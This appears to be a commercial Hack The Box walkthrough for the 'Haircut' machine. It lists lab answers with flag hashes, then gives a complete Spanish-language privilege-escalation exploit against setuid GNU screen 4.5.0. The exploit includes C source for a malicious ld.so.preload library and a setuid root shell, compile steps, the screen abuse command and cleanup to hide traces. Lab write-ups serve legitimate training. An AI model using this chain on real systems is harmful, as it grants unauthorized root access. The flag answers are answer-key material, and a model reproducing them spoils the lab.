# ⚡ SecLabs Playbook: Haircut

![SecLabs](https://img.shields.io/badge/SecLabs-Offensive%20Playbook-0ea5e9?style=flat-square) ![Platform](https://img.shields.io/badge/Lab-Hack%20The%20Box-22c55e?style=flat-square) ![OS](https://img.shields.io/badge/OS-Linux-f97316?style=flat-square) ![Difficulty](https://img.shields.io/badge/Tier-Medium-8b5cf6?style=flat-square)

> **SecLabs Guides Field Runbook** — Step-by-step offensive playbook for **Haircut** (Hack The Box). Full interactive certification tracks and enterprise runbooks are available on **[seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)**.

---

## 0x01 · Lab Blueprint

| Field | Value |
| :--- | :--- |
| **Machine** | `Haircut` |
| **Platform** | Hack The Box |
| **OS** | Linux |
| **Tier** | Medium |
| **CVE(s)** | N/A |
| **Initial Entry** | Public-Facing Network Service Exploitation |
| **Escalation Path** | Local Privilege Escalation |
| **Maintainer** | SecLabs Offensive Engineering |

---

## 0x02 · Kill-Chain Breakdown

| Stage | Phase | Focus |
| :---: | :--- | :--- |
| **01** | **Discovery** | Port scanning, daemon fingerprinting, and virtual-host/service mapping |
| **02** | **Enumeration** | Endpoint inspection, banner analysis, and credential/CVE discovery |
| **03** | **Foothold** | Public-Facing Network Service Exploitation |
| **04** | **Privilege Escalation** | Local Privilege Escalation |
| **05** | **Post-Exploitation** | Proof capture, lateral movement checks, and defensive validation |

---

## 0x03 · Execution Log & Evidence

> **Assessment Query / Target Milestone:** How many TCP ports are listening on Haircut?

* **Observed Evidence / Output:** 2

![step_01.png](./images/step_01.png)

> **Assessment Query / Target Milestone:** What is the relative path to the directory that is discoverable on the webserver?

* **Observed Evidence / Output:** /uploads

![step_02.png](./images/step_02.png)

> **Assessment Query / Target Milestone:** What is the relative path to the PHP page that checks "Hairdresser's location"?

* **Observed Evidence / Output:** /exposed.php

![step_03.png](./images/step_03.png)

![step_04.png](./images/step_04.png)

> **Assessment Query / Target Milestone:** What common Linux program / library is the site using to fetch webpages?

* **Observed Evidence / Output:** curl

![step_05.png](./images/step_05.png)

> **Assessment Query / Target Milestone:** What is the single character curl option to save a file to the given location?

* **Observed Evidence / Output:** O

> **Assessment Query / Target Milestone:** What user is the website running as?

* **Observed Evidence / Output:** www-data 

![step_06.png](./images/step_06.png)

![step_07.png](./images/step_07.png)

![step_08.png](./images/step_08.png)

**Submit the flag located in the maria user's home directory.**

* **Observed Evidence / Output:** 18a4d7ec7fdb788a666d77c601c9914c

![step_09.png](./images/step_09.png)

> **Assessment Query / Target Milestone:** What is the full path of the file owned by root that has the SetUID permission and has to do with terminal management?

* **Observed Evidence / Output:** fe0735e95f5cc665993b2653cc28c844

![step_10.png](./images/step_10.png)

![step_11.png](./images/step_11.png)

> 
> 
> 
> # Haircut (HTB) – Privesc con `screen` 4.5.0 (ld.so.preload)
> 
> ## 0) Requisitos rápidos (sanity check)
> 
> ```bash
> bash
> CopiarEditar
> screen -v                          # Debe ser 4.5.0
> ls -l $(command -v screen)         # Debe tener SUID root: -rwsr-xr-x root root ...
> 
> ```
> 
> > Si no es 4.5.0 o no es SUID → este vector no aplica.
> > 
> 
> ---
> 
> ## 1) Fix del entorno de compilación
> 
> En la víctima (no en tu Kali) a veces `gcc` no encuentra `cc1` por PATH roto o instalación mínima.
> 
> ```bash
> bash
> CopiarEditar
> export PATH=/usr/bin:/bin:/usr/sbin:/sbin:$PATH
> which gcc || echo "gcc no está instalado en la víctima"
> 
> ```
> 
> - **Error que viste:** `gcc: error trying to exec 'cc1': execvp: No such file or directory`
>     
>     **Causa:** PATH incorrecto / toolchain incompleto.
>     
>     **Mitigación:** Ajustar PATH como arriba. Si **no hay gcc**, compila en tu Kali los binarios/so y súbelos a `/tmp` de la víctima.
>     
> 
> ---
> 
> ## 2) Biblioteca maliciosa (`/tmp/libhax.so`)
> 
> **Objetivo:** aprovechar `ld.so.preload` to execute nuestro constructor al arrancar cualquier binario setuid (o al forzar carga). El constructor cambia owner/perm de `/tmp/rootshell`, borra preload y sale.
> 
> ### 2.1) Fuente corregido (con *headers* correctos)
> 
> > Tus “implicit declaration” venían por falta de headers: chmod() está en <sys/stat.h>, chown()/unlink() en <unistd.h>.
> > 
> 
> ```c
> c
> CopiarEditar
> // /tmp/libhax.c
> #include <stdio.h>
> #include <sys/types.h>
> #include <sys/stat.h>   // chmod()
> #include <unistd.h>     // chown(), unlink()
> 
> __attribute__((constructor))
> void dropshell(void) {
>     chown("/tmp/rootshell", 0, 0);
>     chmod("/tmp/rootshell", 04755);
>     unlink("/etc/ld.so.preload");
>     printf("[+] done!\n");
> }
> 
> ```
> 
> ### 2.2) Guardar y compilar
> 
> ```bash
> bash
> CopiarEditar
> cat > /tmp/libhax.c <<'EOF'
> #include <stdio.h>
> #include <sys/types.h>
> #include <sys/stat.h>
> #include <unistd.h>
> 
> __attribute__((constructor))
> void dropshell(void) {
>     chown("/tmp/rootshell", 0, 0);
>     chmod("/tmp/rootshell", 04755);
>     unlink("/etc/ld.so.preload");
>     printf("[+] done!\n");
> }
> EOF
> 
> gcc -fPIC -shared -o /tmp/libhax.so /tmp/libhax.c -ldl
> 
> ```
> 
> - **Si aún sale el warning de `chmod`/`chown`:** revisa que pegaste **exactamente** los `#include` y que no hay caracteres raros.
> - **Si no hay `gcc`:** compílalo en tu Kali y súbelo:
>     
>     ```bash
>     bash
>     CopiarEditar
>     # En Kali
>     gcc -fPIC -shared -o libhax.so libhax.c -ldl
>     # Subir a víctima como /tmp/libhax.so
>     
>     ```
>     
> 
> ---
> 
> ## 3) Rootshell SUID (`/tmp/rootshell`)
> 
> **Objetivo:** tener un binario que eleve a root cuando el preload dispare el constructor.
> 
> ### 3.1) Fuente corregido
> 
> > Usamos execl("/bin/sh", "sh", "-p", NULL) para mantener privilegios (-p en dash/bash). Añadimos headers de set*id() y execl().
> > 
> 
> ```c
> c
> CopiarEditar
> // /tmp/rootshell.c
> #include <unistd.h>   // setuid, setgid, seteuid, setegid, execl
> #include <stdlib.h>
> 
> int main(void) {
>     setuid(0); setgid(0);
>     seteuid(0); setegid(0);
>     execl("/bin/sh", "sh", "-p", NULL);
>     return 0;
> }
> 
> ```
> 
> ### 3.2) Guardar y compilar
> 
> ```bash
> bash
> CopiarEditar
> cat > /tmp/rootshell.c <<'EOF'
> #include <unistd.h>
> #include <stdlib.h>
> 
> int main(void) {
>     setuid(0); setgid(0);
>     seteuid(0); setegid(0);
>     execl("/bin/sh", "sh", "-p", NULL);
>     return 0;
> }
> EOF
> 
> gcc -o /tmp/rootshell /tmp/rootshell.c
> 
> ```
> 
> - **Tus warnings anteriores** (`implicit declaration of setuid/setgid/.../execvp`) → faltaban `<unistd.h>` y además `execvp` estaba mal usado (necesita `argv[]`). Con `execl` evitamos eso.
> 
> ---
> 
> ## 4) Abusar de `screen` para escribir `/etc/ld.so.preload`
> 
> **Objetivo:** inyectar la ruta de nuestra `.so` en `ld.so.preload` usando la funcionalidad SUID de `screen`.
> 
> ```bash
> bash
> CopiarEditar
> umask 000
> /usr/bin/screen -D -m -L ld.so.preload echo -ne '\n/tmp/libhax.so'
> /usr/bin/screen -ls
> 
> ```
> 
> - `umask 000`: asegura permisos mundiales al archivo que se cree.
> - El primer comando **fuerza a `screen` (SUID root)** a crear/escribir `ld.so.preload` con la línea `/tmp/libhax.so`.
> - `screen -ls` **dispara la carga** y por tanto el constructor de `libhax.so`.
> 
> **Verifica:**
> 
> ```bash
> bash
> CopiarEditar
> cat /etc/ld.so.preload    # Debe contener: /tmp/libhax.so
> 
> ```
> 
> ---
> 
> ## 5) Gana root y limpia (OPSEC)
> 
> ```bash
> bash
> CopiarEditar
> /tmp/rootshell
> id
> # Deberías ser root
> 
> # Limpieza (muy importante):
> : > /etc/ld.so.preload
> rm -f /tmp/libhax.so /tmp/libhax.c /tmp/rootshell.c
> # (Opcional) deja /tmp/rootshell o bórralo si ya pillaste la flag
> 
> ```
> 
> ---
> 
> ## 6) Validación final
> 
> ```bash
> bash
> CopiarEditar
> file /tmp/rootshell
> # Debe ser ELF 64-bit (o 32-bit según la máquina), dinámicamente enlazado, not stripped
> 
> ls -l /tmp/rootshell
> # Tras el exploit, owner debe ser root y modo -rwsr-xr-x (4755)
> 
> ```
> 
> Flag:
> 
> ```bash
> bash
> CopiarEditar
> cat /root/root.txt
> 
> ```
>

---

## 0x04 · Hardening & Verification Matrix

| Vector | Remediation Control | Verification Command |
| :--- | :--- | :--- |
| **Public-Facing Network Service Exploitation** | Audit listening sockets via `ss -tulpn`, apply UFW / iptables rules, and patch daemon binaries. | `nmap -p- --open -T4 $TARGET_IP` |
| **Local Privilege Escalation** | Apply OS kernel security updates and implement centralized secret management. | `uname -r && apt-get -s upgrade | grep -i security` |

---

## 0x05 · MITRE ATT&CK Reference

| Tactic | Technique ID | Technique Name | Technical Application in Engagement |
| :--- | :--- | :--- | :--- |
| **Reconnaissance** | `T1595.002` | Active Scanning: Vulnerability Scanning | Automated and manual port scanning, banner grabbing, and service discovery |
| **Initial Access** | `T1190` | Exploit Public-Facing Application | Exploitation of exposed network/web service (Public-Facing Network Service Exploitation) |
| **Execution** | `T1059` | Command and Scripting Interpreter | Interactive reverse shell execution and remote command dispatch |
| **Privilege Escalation** | `T1068 / T1548` | Abuse Elevation Control Mechanism / Exploitation | Local elevation to administrative/root privileges (Local Privilege Escalation) |

---

### 🔐 Master Certification Runbooks (SecLabs Guides)

- 🌐 **Interactive Guides Portal:** [https://seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)
- 🛒 **Instant License Store:** [https://seclabs-guides.myshoppex.io](https://seclabs-guides.myshoppex.io)
- 💬 **Telegram Support:** [@seclabs_support](https://t.me/seclabs_support)
